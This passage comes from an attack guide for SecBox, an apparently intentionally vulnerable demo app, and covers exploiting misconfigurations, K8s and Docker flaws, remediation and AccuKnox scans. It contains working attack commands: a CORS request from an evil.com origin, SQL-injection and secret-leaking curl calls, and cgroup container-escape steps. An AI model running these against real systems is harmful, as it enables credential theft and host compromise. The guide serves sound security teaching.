  -d '{"filename":"/app/src/config/credentials.js"}' | jq '.content'
```

---

### 4.5 Security Misconfiguration — CWE-200

**Severity:** 🟡 Medium
**Detection:** AccuKnox KSPM / CWPP (Runtime)
**Difficulty:** ⭐ Easy
**Location:** Multiple — `server.js`, `middleware/auth.js`

#### What

Multiple security misconfigurations exist throughout the application: overly permissive CORS policy, verbose error messages exposing stack traces, debug endpoints revealing system information, and sensitive data returned in authentication responses.

#### How to Exploit

**1. CORS Misconfiguration:**

```bash
# CORS allows any origin to make authenticated requests
curl -s -X GET http://localhost:3000/api/health \
  -H 'Origin: https://evil.com' \
  -H 'Cookie: session=stolen' | jq
# Response includes: Access-Control-Allow-Origin: *
```

This enables cross-origin attacks where a malicious site can make authenticated requests on behalf of a victim.

**2. Verbose Error Messages:**

```bash
# Trigger an error with invalid data to see stack traces
curl -s "http://localhost:3000/api/search?q=" | jq '.'
# Returns: {"error": "Search query required"}

# Trigger a 500 error with SQL injection to see stack traces
curl -s "http://localhost:3000/api/search?q='" | jq '.'
# Exposes: sql_error, stack trace information
```

**3. Health Endpoint Leaks:**

```bash
# The health endpoint exposes environment variables
curl -s http://localhost:3000/api/health | jq '.env'
# Returns: JWT_SECRET, DB_PATH, AWS_ACCESS_KEY_ID
```

**4. Login Response Exposes Sensitive Data:**

```bash
# Login returns credit card number and API key
curl -s -X POST http://localhost:3000/api/login \
  -H 'Content-Type: application/json' \
  -d '{"username":"admin","password":"password123"}' | jq '.user | {credit_card, api_key}'
```

---

## 5. 🧱 Infrastructure Vulnerabilities

These are detected by AccuKnox KSPM and CWPP through configuration scanning, not by interacting with the running application.

---

### 5.1 K8s Security Misconfiguration

**Severity:** 🔴 Critical
**Detection:** AccuKnox KSPM
**Location:** `kubernetes/deployment.yaml`

#### What

The Kubernetes deployment manifest contains multiple security violations: privileged container, root user, `hostPID: true`, no resource limits, and secrets as environment variables.

#### How to Detect (with `kubectl`)

```bash
# 1. Check security context
kubectl get pod -n secbox-demo -o jsonpath='{.items[*].spec.containers[*].securityContext}' | jq

# 2. Check for privileged mode
kubectl get pod -n secbox-demo -o json | jq '.items[].spec.containers[].securityContext.privileged'
# true

# 3. Check for root user
kubectl get pod -n secbox-demo -o json | jq '.items[].spec.containers[].securityContext.runAsUser'
# 0 (root)

# 4. Check for hostPID
kubectl get pod -n secbox-demo -o json | jq '.items[].spec.hostPID'
# true

# 5. Check for no resource limits
kubectl get pod -n secbox-demo -o json | jq '.items[].spec.containers[].resources'
# {}

# 6. Check for secrets in env vars
kubectl get pod -n secbox-demo -o json | jq '.items[].spec.containers[].env[] | select(.name | test("SECRET|KEY|PASSWORD"))'
```

#### Exploitation from inside the pod

```bash
# If you have command injection (CVE-78), from inside a privileged container:
# 1. Check if you can access the host
cat /proc/1/environ  # Shows host process environment

# 2. Escape via cgroup (container escape)
mkdir /sys/fs/cgroup/exploit
echo 1 > /sys/fs/cgroup/exploit/notify_on_release
echo "$(host_root)" > /sys/fs/cgroup/exploit/release_agent

# 3. Access host Docker socket (if mounted)
ls -la /var/run/docker.sock

# 4. List other pods via K8s API (if SA has broad permissions)
curl -s -k https://kubernetes.default.svc/api/v1/namespaces
```

#### Remediation

```yaml
# ✅ SECURE K8s deployment
apiVersion: apps/v1
kind: Deployment
spec:
  template:
    spec:
      # Remove hostPID
      hostPID: false
      # Add security context at pod level
      securityContext:
        runAsNonRoot: true
        seccompProfile:
          type: RuntimeDefault
      containers:
        - securityContext:
            runAsUser: 1001
            runAsGroup: 1001
            allowPrivilegeEscalation: false
            privileged: false
            readOnlyRootFilesystem: true
            capabilities:
              drop: ["ALL"]
          resources:
            requests:
              memory: "128Mi"
              cpu: "250m"
            limits:
              memory: "256Mi"
              cpu: "500m"
          envFrom:
            # Use secrets refs, not literal values
            - secretRef:
                name: secbox-secrets
```

---

### 5.2 Docker Misconfiguration

**Severity:** 🟡 Medium
**Detection:** AccuKnox CWPP / ASPM (Container Image Scanning)
**Location:** `backend/Dockerfile`

#### What

The Dockerfile has multiple issues: runs as root, uses non-pinned `latest` base image, includes unnecessary packages, bakes secrets into image layers, and exposes debug ports.

#### How to Detect

```bash
# 1. Check image layers with diver for secrets
brew install dive
dive th3v3ng34nc3/secbox:latest
# Look for credentials.js and .env in layer history

# 2. Scan for root user
docker run --rm th3v3ng34nc3/secbox:latest whoami
# root

# 3. Check image for secrets
docker history th3v3ng34nc3/secbox:latest
# Look for ENV commands exposing secrets

# 4. Trivy vulnerability scan
trivy image th3v3ng34nc3/secbox:latest
```

#### Remediation

```dockerfile
# ✅ SECURE Dockerfile
FROM node:20-slim@sha256:abcd1234... AS builder
WORKDIR /app
COPY package*.json ./
RUN npm ci --only=production

FROM node:20-slim@sha256:abcd1234...
# Create non-root user
RUN groupadd -r secbox && useradd -r -g secbox -m secbox
USER secbox

WORKDIR /app
COPY --from=builder --chown=secbox:secbox /app/node_modules ./node_modules
COPY --chown=secbox:secbox src/ ./src/

# Remove unnecessary packages
# No curl/wget/netcat in production

# Use ARG not ENV for build-time values
ARG NODE_ENV=production
ENV NODE_ENV=$NODE_ENV

# Don't expose debug ports
EXPOSE 3000

# Add security labels
LABEL security.seccomp="default"
LABEL security.apparmor="runtime/default"

CMD ["node", "src/server.js"]
```

---

## 6. Remediation Summary Table

| # | Vulnerability | Priority | Fix | Effort |
|---|---|---|---|---|
| 2.1 | Leaked AWS Secret | P0 | Delete from source → env vars → IAM role | Low |
| 2.2 | SQL Injection | P0 | Parameterized queries everywhere | Med |
| 2.3 | Stored XSS | P0 | Output encoding + CSP + input sanitization | Med |
| 2.4 | Leaked GCP SA Key | P0 | Delete file → Workload Identity | Med |
| 2.5 | Command Injection | P0 | Remove exec() → spawnFile() + validation | Low |
| 3.1 | Reflected XSS | P1 | Output encode reflected values | Low |
| 3.2 | IDOR | P1 | Add ownership verification middleware | Med |
| 3.3 | SSRF | P1 | URL allowlist + disable redirects | Med |
| 3.4 | Broken Auth | P1 | Strong JWT secret + expiry + rate limit | Low |
| 4.1 | Insecure Deserialization | P1 | Validate deserialized data | Low |
| 4.2 | Mass Assignment | P2 | Whitelist allowed update fields | Low |
| 4.3 | Hardcoded Key | P2 | Use KMS/vault for key management | Low |
| 4.4 | Directory Traversal | P2 | Path sanitization + chroot jail | Med |
| 4.5 | Security Misconfiguration | P2 | Remove CORS * → origin whitelist | Low |
| 5.1 | K8s Misconfig | P0 | SecurityContext + pod security policies | Low |
| 5.2 | Docker Misconfig | P1 | Non-root user + pin versions + drop caps | Low |

---

## 7. Detection with AccuKnox

### AccuKnox ASPM — Detects:

| Capability | Vulnerabilities |
|---|---|
| **SAST (Static Analysis)** | SQLi, XSS, Command Injection, IDOR, Mass Assignment, Hardcoded Keys |
| **Secret Scanning** | Leaked AWS keys, GCP SA keys, JWT secrets, Encryption keys |
| **SCA (Composition Analysis)** | `better-sqlite3`, `jsonwebtoken` versions in package.json |
| **DAST (Dynamic Analysis)** | Reflected XSS, IDOR, Sensitive Data Exposure |

### AccuKnox KSPM — Detects:

| Capability | Findings |
|---|---|
| **Pod Security** | privileged: true, runAsUser: 0, hostPID: true |
| **Workload Config** | No resource limits, latest tag, env var secrets |
| **Network Policy** | CORS: *, NodePort exposure, no NetworkPolicy |

### AccuKnox CWPP — Detects:

| Capability | Findings |
|---|---|
| **Runtime Monitoring** | Command injection via exec(), SSRF outbound requests |
| **File Integrity** | Credential files read/monitored |
| **Container Drift** | Shell spawned in running container |

### Running AccuKnox Scans

```bash
# ASPM SAST scan
accuknox sast --path backend/src --format sarif

# Secret scanning
accuknox secrets --path . --exclude node_modules

# KSPM cluster scan
accuknox kspm --context my-cluster --namespace secbox-demo

# CWPP runtime scan
accuknox runtime --pid $(docker inspect -f '{{.State.Pid}}' secbox-demo)
```

---

*This attack guide was created for authorized security demonstration purposes and accompanies the SecBox intentionally vulnerable application maintained by **th3-v3ng34nc3 (Aditya Raj)**.*
